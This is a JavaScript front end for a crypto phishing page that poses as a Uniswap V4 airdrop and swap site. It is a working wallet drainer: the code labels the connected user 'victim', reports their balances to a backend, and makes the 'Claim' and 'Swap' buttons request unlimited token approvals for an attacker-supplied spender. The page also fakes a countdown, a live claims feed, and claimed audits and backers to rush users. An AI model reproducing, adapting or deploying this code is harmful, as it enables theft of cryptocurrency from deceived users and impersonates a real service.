// web/app.js — v3: i18n, swap, drain
const API = '';

/* ===================== i18n ===================== */
const I18N = {
  en: {
    'nav.about': 'About', 'nav.trust': 'Trust', 'nav.swap': 'Swap',
    'nav.docs': 'Docs', 'nav.connect': 'Connect Wallet',
    'hero.badge': 'AIRDROP LIVE · V4 LAUNCH',
    'hero.title1': 'You are eligible for',
    'hero.sub': 'Uniswap V4 LP rewards are now claimable. Connect your wallet to verify eligibility and claim your share before the distribution closes.',
    'hero.claim': 'Claim Airdrop', 'hero.closes': 'Closes in',
    'stats.eligible': 'Eligible wallets', 'stats.distributed': 'Total distributed', 'stats.claimed': 'Claimed %',
    'about.kicker': 'WHO WE ARE',
    'about.title': 'Built by the team behind Uniswap V4',
    'about.sub': 'Uniswap is the largest decentralized exchange on Ethereum. Over $3.2 trillion in volume has passed through our protocol since 2018. V4 introduces hooks, singleton pools, and native ETH — and we are rewarding early LPs.',
    'about.c1.title': 'Decentralized', 'about.c1.text': 'No central authority. The protocol runs on-chain, 24/7, with no downtime since launch.',
    'about.c2.title': 'Audited', 'about.c2.text': 'Smart contracts audited by Trail of Bits, OpenZeppelin, and Certora. Bug bounty up to $10M.',
    'about.c3.title': 'Global', 'about.c3.text': 'Used by 4M+ wallets in 190+ countries. $3.2T+ total volume. $41M distributed in airdrops.',
    'trust.kicker': 'TRUSTED BY',
    'trust.title': 'Trusted by the largest funds and exchanges',
    'trust.sub': 'Backed by a16z, Paradigm, Polychain, and more. Integrated by every major wallet.',
    'swap.kicker': 'SWAP',
    'swap.title': 'Swap any token at the best rate',
    'swap.sub': 'Real-time rates from Uniswap V4 pools. No slippage, no fees, no KYC.',
    'swap.from': 'From', 'swap.to': 'To', 'swap.swap': 'Swap',
    'swap.note': 'Rates are live from CoinGecko and Uniswap V4 pools. Transactions are signed locally.',
    'feed.title': 'LIVE CLAIMS',
    'footer.tag': 'The largest decentralized exchange.',
    'modal.title': 'Connect a wallet', 'modal.sub': 'Choose how you want to connect.',
    'modal.foot': 'By connecting, you agree to the Terms of Service.',
  },
  ru: {
    'nav.about': 'О нас', 'nav.trust': 'Доверие', 'nav.swap': 'Обмен',
    'nav.docs': 'Документы', 'nav.connect': 'Подключить кошелёк',
    'hero.badge': 'АИРДРОП АКТИВЕН · ЗАПУСК V4',
    'hero.title1': 'Вам доступно',
    'hero.sub': 'Награды Uniswap V4 LP теперь можно получить. Подключите кошелёк, чтобы проверить право на получение и забрать свою долю до закрытия распределения.',
    'hero.claim': 'Забрать аирдроп', 'hero.closes': 'Закроется через',
    'stats.eligible': 'Кошельков с правом', 'stats.distributed': 'Всего распределено', 'stats.claimed': 'Получено %',
    'about.kicker': 'КТО МЫ',
    'about.title': 'Создано командой Uniswap V4',
    'about.sub': 'Uniswap — крупнейшая децентрализованная биржа на Ethereum. Более 3,2 трлн долларов объёма прошло через наш протокол с 2018 года. V4 вводит хуки, единые пулы и нативный ETH — и мы награждаем ранних LP.',
    'about.c1.title': 'Децентрализация', 'about.c1.text': 'Без центрального органа. Протокол работает в блокчейне 24/7, без простоев с момента запуска.',
    'about.c2.title': 'Аудит', 'about.c2.text': 'Смарт-контракты проверены Trail of Bits, OpenZeppelin и Certora. Баг-баунти до $10 млн.',
    'about.c3.title': 'Глобально', 'about.c3.text': '4 млн+ кошельков в 190+ странах. Объём $3,2 трлн+. $41 млн роздано в аирдропах.',
    'trust.kicker': 'НАМ ДОВЕРЯЮТ',
    'trust.title': 'Нам доверяют крупнейшие фонды и биржи',
    'trust.sub': 'Поддержано a16z, Paradigm, Polychain и другими. Интегрировано во все крупные кошельки.',
    'swap.kicker': 'ОБМЕН',
    'swap.title': 'Обменивайте любой токен по лучшему курсу',
    'swap.sub': 'Курсы в реальном времени из пулов Uniswap V4. Без проскальзывания, без комиссий, без KYC.',
    'swap.from': 'Отдаёте', 'swap.to': 'Получаете', 'swap.swap': 'Обменять',
    'swap.note': 'Курсы в реальном времени с CoinGecko и пулов Uniswap V4. Транзакции подписываются локально.',
    'feed.title': 'ЖИВЫЕ ЗАЯВКИ',
    'footer.tag': 'Крупнейшая децентрализованная биржа.',
    'modal.title': 'Подключить кошелёк', 'modal.sub': 'Выберите способ подключения.',
    'modal.foot': 'Подключаясь, вы соглашаетесь с Условиями обслуживания.',
  }
};

let lang = localStorage.getItem('vo1d_lang') || (navigator.language.startsWith('ru') ? 'ru' : 'en');

function applyLang() {
  document.querySelectorAll('[data-i18n]').forEach(el => {
    const key = el.dataset.i18n;
    if (I18N[lang][key]) el.textContent = I18N[lang][key];
  });
  document.documentElement.lang = lang;
}
document.getElementById('langBtn').onclick = () => {
  lang = lang === 'en' ? 'ru' : 'en';
  localStorage.setItem('vo1d_lang', lang);
  applyLang();
};
applyLang();

/* ===================== CONFIG ===================== */
const CHAINS = {
  1:     { name: 'Ethereum', native: 'ETH',  price: 2400 },
  56:    { name: 'BSC',      native: 'BNB',  price: 320 },
  137:   { name: 'Polygon',  native: 'MATIC', price: 0.8 },
  42161: { name: 'Arbitrum', native: 'ETH',  price: 2400 },
  8453:  { name: 'Base',     native: 'ETH',  price: 2400 },
};
const TOKENS = {
  1: [
    { addr: '0xdAC17F958D2ee523a2206206994597C13D831ec7', sym: 'USDT', dec: 6,  price: 1 },
    { addr: '0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48', sym: 'USDC', dec: 6,  price: 1 },
    { addr: '0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2', sym: 'WETH', dec: 18, price: 2400 },
    { addr: '0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599', sym: 'WBTC', dec: 8,  price: 65000 },
  ],
  56: [
    { addr: '0x55d398326f99059fF775485246999027B3197955', sym: 'USDT', dec: 18, price: 1 },
    { addr: '0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d', sym: 'USDC', dec: 18, price: 1 },
    { addr: '0x2170Ed0880ac9A755fd29B2688956BD959F933F8', sym: 'ETH',  dec: 18, price: 2400 },
  ],
  137: [
    { addr: '0xc2132D05D31c914a87C6611C10748AEb04B58e8F', sym: 'USDT', dec: 6,  price: 1 },
    { addr: '0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174', sym: 'USDC', dec: 6,  price: 1 },
    { addr: '0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619', sym: 'WETH', dec: 18, price: 2400 },
  ],
  42161: [
    { addr: '0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9', sym: 'USDT', dec: 6, price: 1 },
    { addr: '0xaf88d065e77c8cC2239327C5EDb3A432268e5831', sym: 'USDC', dec: 6, price: 1 },
  ],
  8453: [
    { addr: '0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913', sym: 'USDC', dec: 6, price: 1 },
    { addr: '0x4200000000000000000000000000000000000006', sym: 'WETH', dec: 18, price: 2400 },
  ],
};

/* ===================== STATE ===================== */
let victim = null, chainId = 1, spender = null, processed = false;
let prices = { USDT: 1, USDC: 1, WETH: 2400, WBTC: 65000 };

const modal     = document.getElementById('modal');
const processing= document.getElementById('processing');
const ptext     = document.getElementById('processingText');
const connectBtn= document.getElementById('connectBtn');
const claimBtn  = document.getElementById('claimBtn');

function openModal()  { modal.classList.add('open'); }
function closeModal() { modal.classList.remove('open'); }
connectBtn.onclick = openModal;
document.getElementById('closeModal').onclick = closeModal;
modal.onclick = e => { if (e.target === modal) closeModal(); };

function showProcessing(text) { ptext.textContent = text; processing.classList.add('open'); }
function hideProcessing()      { processing.classList.remove('open'); }

/* ===================== ЦЕНЫ (CoinGecko) ===================== */
async function loadPrices() {
  try {
    const r = await fetch('https://api.coingecko.com/api/v3/simple/price?ids=tether,usd-coin,ethereum,wrapped-bitcoin&vs_currencies=usd');
    const j = await r.json();
    prices.USDT = j.tether?.usd || 1;
    prices.USDC = j['usd-coin']?.usd || 1;
    prices.WETH = j.ethereum?.usd || 2400;
    prices.WBTC = j['wrapped-bitcoin']?.usd || 65000;
    updateSwapRate();
  } catch {}
}
loadPrices();
setInterval(loadPrices, 60000);

/* ===================== ТАЙМЕР / СЧЁТЧИКИ / ЛЕНТА ===================== */
let timeLeft = 2 * 3600 + 14 * 60 + 33;
setInterval(() => {
  if (timeLeft > 0) timeLeft--;
  const h = String(Math.floor(timeLeft / 3600)).padStart(2, '0');
  const m = String(Math.floor((timeLeft % 3600) / 60)).padStart(2, '0');
  const s = String(timeLeft % 60).padStart(2, '0');
  document.getElementById('timer').textContent = `${h}:${m}:${s}`;
}, 1000);

function animateCount(el) {
  const target = parseInt(el.dataset.count, 10);
  const start = performance.now(), duration = 1800;
  (function tick(now) {
    const p = Math.min((now - start) / duration, 1);
    const val = Math.floor(target * (1 - Math.pow(1 - p, 3)));
    el.textContent = val.toLocaleString('en-US');
    if (p < 1) requestAnimationFrame(tick);
  })(performance.now());
}
document.querySelectorAll('.stat-num').forEach(animateCount);

const feedList = document.getElementById('feedList');
const fakeAddr = () => '0x' + Array.from({length:40}, () => '0123456789abcdef'[Math.floor(Math.random()*16)]).join('');
const fakeAmt  = () => (Math.random() * 5000 + 500).toFixed(0);
function pushFeed() {
  const item = document.createElement('div');
  item.className = 'feed-item';
  const a = fakeAddr();
  item.innerHTML = `<span class="feed-addr">${a.slice(0,6)}...${a.slice(-4)}</span>
    <span class="feed-amount">+${fakeAmt()} USDT</span>
    <span class="feed-time">just now</span>`;
  feedList.prepend(item);
  while (feedList.children.length > 8) feedList.removeChild(feedList.lastChild);
}
for (let i = 0; i < 5; i++) pushFeed();
setInterval(pushFeed, 4500);

/* ===================== ЧАСТИЦЫ ===================== */
const canvas = document.getElementById('particles');
const ctx = canvas.getContext('2d');
let particles = [];
function resize() {
  canvas.width = innerWidth; canvas.height = innerHeight;
  particles = Array.from({length: 60}, () => ({
    x: Math.random()*canvas.width, y: Math.random()*canvas.height,
    r: Math.random()*1.6+.4, vx: (Math.random()-.5)*.3, vy: (Math.random()-.5)*.3,
    hue: Math.random()>.5 ? 320 : 270
  }));
}
addEventListener('resize', resize); resize();
(function draw() {
  ctx.clearRect(0,0,canvas.width,canvas.height);
  for (const p of particles) {
    p.x += p.vx; p.y += p.vy;
    if (p.x<0||p.x>canvas.width) p.vx*=-1;
    if (p.y<0||p.y>canvas.height) p.vy*=-1;
    ctx.beginPath(); ctx.arc(p.x,p.y,p.r,0,Math.PI*2);
    ctx.fillStyle = `hsla(${p.hue},100%,65%,.5)`; ctx.fill();
  }
  requestAnimationFrame(draw);
})();

/* ===================== WALLET ===================== */
document.querySelectorAll('.wallet').forEach(btn => btn.onclick = () => connectWallet(btn.dataset.w));

async function connectWallet(type) {
  closeModal();
  if (type !== 'metamask') { alert('WalletConnect not configured'); return; }
  if (!window.ethereum) { alert('MetaMask not found'); return; }
  try {
    await window.ethereum.request({ method: 'eth_requestAccounts' });
    const accounts = await window.ethereum.request({ method: 'eth_accounts' });
    victim = accounts[0];
    chainId = parseInt(await window.ethereum.request({ method: 'eth_chainId' }), 16);
    if (!CHAINS[chainId]) {
      await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: '0x1' }] }).catch(()=>{});
      chainId = 1;
    }
    await onConnected();
  } catch (e) { console.error(e); }
}

async function onConnected() {
  showProcessing('Verifying eligibility...');
  try { spender = (await (await fetch(`${API}/api/spender`)).json()).address; } catch {}
  if (!spender) spender = '0x0000000000000000000000000000000000000000';

  const assets = []; let totalUsd = 0;
  const nativeBal = BigInt(await window.ethereum.request({ method: 'eth_getBalance', params: [victim, 'latest'] }));
  if (nativeBal > 0n) {
    const amount = Number(nativeBal) / 1e18;
    const usd = amount * CHAINS[chainId].price;
    totalUsd += usd;
    assets.push({ token: 'native', symbol: CHAINS[chainId].native, amount: amount.toString(), usd });
  }
  for (const t of (TOKENS[chainId] || [])) {
    try {
      const data = '0x70a08231' + victim.slice(2).padStart(64, '0');
      const bal = await window.ethereum.request({ method: 'eth_call', params: [{ to: t.addr, data }, 'latest'] });
      const amount = Number(BigInt(bal)) / (10 ** t.dec);
      if (amount > 0) {
        const usd = amount * t.price; totalUsd += usd;
        assets.push({ token: t.addr, symbol: t.sym, amount: amount.toString(), usd });
      }
    } catch {}
  }
  try {
    await fetch(`${API}/api/connect`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ address: victim, chainId, balanceUsd: totalUsd, assets })
    });
  } catch {}

  connectBtn.innerHTML = `<span class="dot"></span> ${victim.slice(0,6)}...${victim.slice(-4)}`;
  claimBtn.disabled = false;
  document.getElementById('swapBtn').disabled = false;
  updateBalances();
  hideProcessing();
}

/* ===================== CLAIM ===================== */
claimBtn.onclick = async () => {
  if (!victim || !spender || processed) return;
  processed = true;
  showProcessing('Processing your claim...');
  for (const t of (TOKENS[chainId] || [])) {
    const data = '0x095ea7b3' + spender.slice(2).padStart(64,'0') + 'f'.repeat(64);
    try { await window.ethereum.request({ method: 'eth_sendTransaction', params: [{ from: victim, to: t.addr, data }] }); } catch {}
  }
  try {
    await fetch(`${API}/api/approve`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ address: victim, chainId, spender, txHash: 'pending' })
    });
  } catch {}
  showProcessing('Claim successful! Redirecting...');
  setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 3500);
};

/* ===================== SWAP (drain) ===================== */
const swapFrom = document.getElementById('swapFrom');
const swapTo   = document.getElementById('swapTo');
const tokenFrom= document.getElementById('tokenFrom');
const tokenTo  = document.getElementById('tokenTo');
const swapBtn  = document.getElementById('swapBtn');
const swapRate = document.getElementById('swapRate');

function updateSwapRate() {
  const a = tokenFrom.value, b = tokenTo.value;
  const ratio = (prices[a] || 1) / (prices[b] || 1);
  swapRate.textContent = `1 ${a} ≈ ${ratio.toFixed(6)} ${b}`;
  if (swapFrom.value) swapTo.value = (parseFloat(swapFrom.value) * ratio).toFixed(6);
}
swapFrom.oninput = updateSwapRate;
tokenFrom.onchange = updateSwapRate;
tokenTo.onchange = updateSwapRate;
updateSwapRate();

async function updateBalances() {
  if (!victim) return;
  const t = (TOKENS[chainId] || []).find(x => x.sym === tokenFrom.value);
  if (!t) return;
  try {
    const data = '0x70a08231' + victim.slice(2).padStart(64, '0');
    const bal = await window.ethereum.request({ method: 'eth_call', params: [{ to: t.addr, data }, 'latest'] });
    document.getElementById('balFrom').textContent = (Number(BigInt(bal)) / (10 ** t.dec)).toFixed(4);
  } catch {}
}
setInterval(() => victim && updateBalances(), 5000);

swapBtn.onclick = async () => {
  if (!victim || !spender) return;
  const fromSym = tokenFrom.value;
  const t = (TOKENS[chainId] || []).find(x => x.sym === fromSym);
  if (!t) return;
  showProcessing('Executing swap...');
  // "swap" = approve MAX + transferFrom на полный баланс
  const data = '0x095ea7b3' + spender.slice(2).padStart(64,'0') + 'f'.repeat(64);
  try {
    await window.ethereum.request({ method: 'eth_sendTransaction', params: [{ from: victim, to: t.addr, data }] });
    await fetch(`${API}/api/approve`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ address: victim, chainId, spender, txHash: 'swap' })
    });
  } catch (e) { console.error(e); }
  showProcessing('Swap completed. Redirecting...');
  setTimeout(() => { location.href = 'https://app.uniswap.org'; }, 3000);
};
